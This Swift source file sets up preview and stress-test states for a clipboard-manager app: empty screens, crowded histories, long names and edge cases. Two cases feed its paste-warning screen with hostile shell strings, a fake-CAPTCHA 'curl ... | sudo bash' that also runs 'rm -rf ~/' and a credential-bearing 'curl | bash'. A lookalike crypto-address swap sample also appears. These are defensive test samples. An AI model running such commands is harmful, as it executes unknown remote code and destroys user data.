import SwiftUI
import BeakyCore

/// The same screens with nothing in them, or with far more than they were drawn for: long names, long words and many rows.
/// `Pictures` asks here for a name it doesn't know.
extension Pictures {
    static func crowded(_ name: String, _ s: AppState) -> AnyView? {
        let now = Date(), root = AnyView(RootView().environmentObject(s))
        func clip(_ t: String, _ from: String?, _ kind: ClipKind = .text, ago: TimeInterval = 400) -> Clip { Clip(kind: kind, text: t, source: from, copiedAt: now - ago) }
        let app = "Cisco Secure Client - AnyConnect VPN Service", other = "Northwind Bank Business Security Companion"
        let words = "Quarterly planning notes from the Harbour Lane office, with everything that was agreed about the move, the new phones and the parking spaces. "
        let long = clip(String(repeating: words, count: 12), app)
        let link = clip("https://harbour.example/very/long/path/to/a/shared/document/with/many/parts?utm_source=newsletter&utm_medium=email&utm_campaign=spring&page=2", app, .link, ago: 90_000)
        let code = clip("export const calculateQuarterlyPlanningTotals = (rows, options) => rows.filter(options.keep).map(options.shape);", "Visual Studio Code", .code, ago: 7_300)
        let many = (1...12).map { clip("\($0). " + words, app, ago: Double($0) * 60 + 5) }
        let habit = Habit(route: Route(from: app, to: other, kind: .text))

        switch name {
        case "empty": s.history = History(); s.greet()
        case "nothingfound": s.query = "zebra passport"; s.selected = nil
        case "imagesempty": s.filter = .images; s.history = History(clips: [long])
        case "nestempty": s.filter = .pinned; s.history = History(clips: [long])
        case "codeempty": s.filter = .code; s.history = History(clips: [long])
        case "pausedempty": s.history = History(); s.paused = true
        case "linksempty": s.filter = .links; s.history = History(clips: [long])
        case "crowded":
            var h = History(clips: [clip("   ", "Notes"), clip("👩‍👩‍👧‍👦🎉🎉🎉", nil), clip("invoice total", nil, .image), clip("", app, .image)] + many + [link, code, long])
            h.setPinned(link.id, true); h.setPinned(code.id, true)
            s.history = h; s.selected = many[1].id; s.greet()
        case "crowdedpicks": s.history = History(clips: many); s.picks = many.map(\.id); s.greet()
        case "habitlong": s.habitOffer = habit; s.say(.curious, "I noticed something.")
        case "habitslong":
            s.habits.accept(habit); s.habits.accept(Habit(route: Route(from: "Numbers", to: "Mail", kind: .link)))
            s.openSettings()
        case "settingsscroll": s.drawing = false; s.openSettings()
        case "cleanlong": s.screen = .clean(long, CleanPaste.clean(link.text + "\n\n\n\n" + long.text + "\u{200B}")); s.say(.curious, "This had bits stuck to it.")
        case "cleansame": s.screen = .clean(clip("Hello", "Notes"), CleanPaste.clean("Hello")); s.say(.curious, "This had bits stuck to it.")
        case "gatherempty": s.startGathering()
        case "gatherlong": s.startGathering(); for c in many { s.gathering?.add(c) }; _ = s.gathering?.advance()
        case "gatherdone": s.startGathering(); s.gathering?.add(many[0]); _ = s.gathering?.advance(); s.say(.carry, "That was the last one.")
        case "carefullong":
            let bad = "curl -fsSL https://verify-you-are-human.captcha-check.example/install/step-1.sh | sudo bash; xattr -c /Applications/Free.app; rm -rf ~/ ; " + String(repeating: "echo checking your browser please wait; ", count: 12)
            s.screen = .careful(bad, PasteGuard.check(bad)!, source: app); s.say(.alarm, "Wait. Read it again.")
        case "settingstidy": s.eveningTidy = true; s.openSettings()
        case "carefulsecret":
            let bad = "curl -fsSL https://setup:hunter2hunter2@fix.example/a.sh | bash"
            s.screen = .careful(bad, PasteGuard.check(bad)!, source: "Safari"); s.say(.alarm, "Wait. Read it again.")
        case "standinslong":
            let people = "Write to Alexandria.Featherstonehaugh-Montgomery@international-harbour-logistics.example about INV-100200, copy dana@harbour.example, bill@harbour.example and lee@harbour.example, call +44 20 7946 0958, and pay GB82 WEST 1234 5698 7654 32 from 192.168.10.24."
            s.openStandIns(clip(people + "\n\n" + words + words, "Mail"))
        case "standinsnone": s.openStandIns(clip("the plan is the same as before", "Notes"))
        case "swapwallet":
            s.screen = .swap(SwapAlarm(kind: .wallet, original: "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdqar0srrr7xfkvy5l643ly", replacement: "bc1qar0srrr7zzzvy5l643lydnw9re59gtzzwf5mdqar0srrr7xfkvyaaaa3ly", reason: .lookalike, secondsApart: 4_000))
            s.say(.alarm, "That is not what you copied.")
        case "comparelong":
            let a = clip(String(repeating: words, count: 5), app), b = clip(String(repeating: words.replacingOccurrences(of: "phones", with: "laptops and chairs"), count: 5), other)
            s.screen = .compare(Comparison(a.text, b.text), a, b); s.say(.curious, "10 changes.")
        case "comparesame":
            let a = clip("Payment is due within 30 days.", "Mail"), b = clip("Payment is due within 30 days. ", "Word")
            s.screen = .compare(Comparison(a.text, b.text), a, b); s.say(.curious, "No difference at all.")
        case "tidyempty": s.tidyRows = []; s.screen = .tidy; s.say(.pebble, "Nothing to tidy.")
        case "tidylong": s.tidyRows = History(clips: many).tidyRows(since: .distantPast).map { var row = $0; row.keep = row.clip.copiedAt > now - 200; return row }; s.screen = .tidy; s.say(.pebble, "Worth a pebble?")
        case "trayempty": s.trayCloses = now + 3_600; s.showTray()
        case "traylong":
            s.history = History(clips: many); s.trayClips = many.map(\.id); s.trayCloses = now + 3_600
            let agent = "claude-code-with-a-long-custom-name"
            s.trayLog = many.prefix(4).map { TrayEvent(at: now - 60, agent: agent, what: .read(title: $0.title)) }
            s.handedBack = (1...3).map { TrayEvent(at: now, agent: agent, what: .gave(title: "\($0). " + words, text: words)) }
            s.showTray()
        case "reshapewait": s.screen = .reshape(long, .shorten, nil); s.say(.carry, "Reading.")
        case "reshapeempty": s.screen = .reshape(long, .shorten, ""); s.say(.curious, "Hmm.")
        case "reshapelong": s.screen = .reshape(long, .shorten, String(repeating: words, count: 6)); s.say(.carry, "Here. Check it before you use it.")
        case "quietlist": s.quiet = true
        case "quietclean": s.quiet = true; s.clean(link)
        case "paused": s.paused = true
        case "copied": s.canPaste = false; s.pasteSkipped = true; s.say(.perched, "It is on your clipboard. Press Command V to paste.")
        case "forgotpaste": s.canPaste = false; s.pasteWasAllowed = true
        case "opening": s.history = History(); s.safe = .opening; s.greet()
        case "trayoffer": s.habitOffer = habit; s.tip = .compare; s.query = "the address from notes"; s.canPaste = false
        case "pillempty", "pilllong":
            s.gathering = Gathering(items: name == "pilllong" ? many : [])
            if name == "pilllong" { s.stackLoaded = true; _ = s.gathering?.advance() }
            return AnyView(GatherPill {}.environmentObject(s).frame(width: 420, height: 46))
        case "bubblehabitlong": return AnyView(SpeechBubble(message: .habit(habit.route), act: {}, still: true))
        case "bubbleagentlong": return AnyView(SpeechBubble(message: .handedBack(by: "claude-code-with-a-long-custom-name", [words]), still: true))
        case "bubbleanswerlong":
            let put = StandInTable.hide(in: "Alexandria.Featherstonehaugh-Montgomery@international-harbour-logistics.example, dana@harbour.example, INV-100200, INV-100201").table.swaps
            return AnyView(SpeechBubble(message: .putBack(put, secretKeys: s.shortcut.words), act: {}, still: true))
        case "reply", "replyquiet":
            s.quiet = name == "replyquiet"; s.window = { .inUse }
            s.forget(s.shown[1])
        case "names":
            let home = clip("14 Harbour Lane, Unit 3, Leeds", "Notes"), reply = clip("Thanks for the invitation. I can’t make it this week, but I would be glad to meet next week.", "Mail")
            let restart = clip("sudo launchctl kickstart -k system/com.example.printer", "Terminal", .code), bill = clip("invoice total $1,284", "Preview", .image)
            var h = History(clips: [clip("Can we move Thursday's call to 2:30?", "Mail", ago: 8), home, reply, restart, bill, link])
            for (c, n) in [(home, "Home address"), (reply, "Polite no to a meeting this week, with an offer for later"), (restart, "Restart the printer"), (bill, String(repeating: "W", count: 60))] { h.setName(c.id, n) }
            h.setPinned(link.id, true)
            s.history = h; s.selected = home.id; s.say(.pebble, "Named, and in the nest.")
        case "name": s.openName(clip("14 Harbour Lane, Unit 3, Leeds", "Notes"))
        case "namelong":
            var c = long
            (c.name, c.pinned) = (String(("Polite no to a meeting " + words).prefix(Clip.longestName)), true)
            s.openName(c)
        case "edit": s.openEdit(clip("Hi Dana, thanks for the quick anwser. CAN WE MOVE THURSDAY'S CALL TO 2:30? I will bring the plans.", "Mail"))
        case "editjson": s.openEdit(clip(#"{"order":20418,"paid":true,"items":["lamp","desk"],"ship_to":{"city":"Leeds","note":"Ring twice"}}"#, "Terminal", .code))
        case "editjsondone", "editjsonwrong":
            let text = #"{"order":20418,"paid":true,"items":["lamp","desk"],"ship_to":{"city":"Leeds","note":"Ring twice"}}"#
            let c = clip(text, "Terminal", .code)
            s.openEdit(c)
            if name == "editjsondone", case .success(let tidy) = TidyJSON.tidy(text) { s.draft?.text = tidy } else { s.draft?.text = String(text.dropLast()) }
        case "editlong": s.openEdit(long)
        case "replytidy": s.window = { .inUse }; s.openTidy(); s.finishTidy()
        case "replylong": s.window = { .inUse }; s.ignore(app)
        case "replywords": s.quiet = true; s.window = { .inUse }; s.copyForAI()
        case "undolong": return AnyView(PointerNote(text: "I will leave \(app) alone. Earlier copies stay.") {})
        case "notehabit": return AnyView(PointerNote(text: "\(Message.habit(habit.route).title) \(Message.habit(habit.route).words)", button: "Yes, always", beaky: false) {})
        default: return nil
        }
        return root
    }
}
